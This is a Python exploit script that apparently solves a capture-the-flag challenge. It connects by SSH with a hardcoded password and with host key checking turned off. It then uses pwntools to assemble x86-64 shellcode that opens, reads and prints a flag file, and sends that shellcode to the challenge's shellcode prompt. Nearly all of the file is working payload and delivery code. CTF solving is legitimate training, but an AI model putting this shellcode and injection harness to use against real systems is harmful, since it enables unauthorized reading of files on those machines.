#!/usr/bin/env python3
import os
import pty
import re
import select
import signal
import subprocess
import time

HOST = "challenges.ringzer0ctf.com"
PORT = "10127"
USER = "level1"
PASSWORD = "50g8O1R0C42nP7N"
FLAG_RE = re.compile(rb"FLAG-[A-Za-z0-9_{}@!#$%^&*().,+=:/?<>~-]+")


def read_for(fd, seconds, until=None):
    end = time.time() + seconds
    chunks = []
    while time.time() < end:
        r, _, _ = select.select([fd], [], [], 0.1)
        if not r:
            continue
        try:
            data = os.read(fd, 4096)
        except OSError:
            break
        if not data:
            break
        chunks.append(data)
        blob = b"".join(chunks)
        if until and until in blob:
            break
    return b"".join(chunks)


def assemble_shellcode():
    asm = r"""
        xor rax, rax
        push rax
        mov rbx, 0x67616c662e316c65
        push rbx
        mov rbx, 0x76656c2f316c6576
        push rbx
        mov rbx, 0x656c2f656d6f682f
        push rbx
        mov rdi, rsp
        xor rsi, rsi
        xor rdx, rdx
        push 2
        pop rax
        syscall

        mov rdi, rax
        mov rsi, rsp
        xor edx, edx
        mov dh, 2
        xor eax, eax
        syscall

        mov rdx, rax
        push 1
        pop rdi
        xor eax, eax
        mov al, 1
        syscall

        xor edi, edi
        xor eax, eax
        mov al, 60
        syscall
    """
    out = subprocess.check_output(
        ["python3", "-c", "from pwn import *; import sys; context.arch='amd64'; sys.stdout.buffer.write(asm(sys.stdin.read()))"],
        input=asm.encode(),
    )
    return out


def run(shellcode):
    argv = [
        "ssh",
        "-o", "StrictHostKeyChecking=no",
        "-o", "UserKnownHostsFile=/dev/null",
        "-o", "PreferredAuthentications=password",
        "-o", "PubkeyAuthentication=no",
        "-p", PORT,
        f"{USER}@{HOST}",
    ]
    pid, fd = pty.fork()
    if pid == 0:
        os.execvp(argv[0], argv)
    try:
        initial = read_for(fd, 10, b"assword")
        if b"assword" not in initial:
            raise RuntimeError(f"no password prompt: {initial!r}")
        os.write(fd, (PASSWORD + "\n").encode())
        banner = read_for(fd, 10, b"shellcode>")
        if b"shellcode>" not in banner:
            raise RuntimeError(f"no shellcode prompt: {banner!r}")
        escaped = b"".join(f"\\x{b:02x}".encode() for b in shellcode)
        print(f"shellcode_len={len(shellcode)}")
        print(f"shellcode_hex={escaped.decode()}")
        os.write(fd, escaped + b"\n")
        output = read_for(fd, 8)
        print("=== service output ===")
        print(output.decode("latin-1", errors="replace"))
        m = FLAG_RE.search(output)
        if not m:
            raise RuntimeError("flag regex did not match service output")
        print(f"FLAG={m.group(0).decode()}")
        return m.group(0).decode()
    finally:
        try:
            os.kill(pid, signal.SIGTERM)
        except ProcessLookupError:
            pass


if __name__ == "__main__":
    run(assemble_shellcode())
